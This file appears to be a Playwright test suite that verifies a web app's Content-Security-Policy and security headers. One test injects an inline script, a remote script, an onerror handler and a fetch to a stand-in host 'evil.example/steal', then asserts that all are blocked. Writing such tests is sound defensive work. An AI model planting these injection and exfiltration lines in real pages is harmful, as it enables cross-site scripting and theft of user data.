// The Content-Security-Policy from public/_headers, as a real browser applies
// it. server.js sends the same headers as Cloudflare Pages, so every other spec
// also runs under the policy, and a blocked script or request fails it there as
// a console error.
const { test, expect, openApp } = require('../fixtures');

const CSP = /Content Security Policy/;

test('pages are sent with the security headers', async ({ page }) => {
  for (const path of ['/', '/presentation-app/']) {
    const headers = (await page.goto(path)).headers();
    expect(headers['content-security-policy'], path).toContain("default-src 'none'");
    expect(headers['x-content-type-options'], path).toBe('nosniff');
    expect(headers['x-frame-options'], path).toBe('SAMEORIGIN');
  }
});

test('a script that is not part of the page does not run and sends nothing out', async ({ page, consoleErrors }) => {
  await openApp(page);
  const outside = [];
  await page.route('https://evil.example/**', (r) => { outside.push(r.request().url()); return r.fulfill({ body: '' }); });
  const ran = await page.evaluate(async () => {
    const script = document.createElement('script');
    script.textContent = 'window.ranInline = true';
    document.body.append(script);
    const remote = document.createElement('script');
    remote.src = 'https://evil.example/x.js';
    document.body.append(remote);
    const div = document.createElement('div');
    div.innerHTML = '<img src="data:image/png;base64,AAAA" onerror="window.ranHandler = true"><img src="https://evil.example/pixel">';
    document.body.append(div);
    const sent = await fetch('https://evil.example/steal').then(() => true, () => false);
    await new Promise((r) => setTimeout(r, 300));
    return { inline: !!window.ranInline, handler: !!window.ranHandler, sent };
  });
  expect(ran).toEqual({ inline: false, handler: false, sent: false });
  expect(outside).toEqual([]);
  // These are the errors this test asked for; anything else still fails it.
  expect(consoleErrors.filter((e) => CSP.test(e)).length).toBeGreaterThanOrEqual(4);
  const own = consoleErrors.filter((e) => !CSP.test(e));
  consoleErrors.length = 0;
  expect(own).toEqual([]);
});

test('the presentation works under the policy', async ({ page }) => {
  await page.goto('/presentation-app/');
  await expect(page.locator('#slide-counter')).toHaveText('01 / 10');
  await page.locator('#btn-next').click();
  await expect(page.locator('#slide-counter')).toHaveText('02 / 10');
});
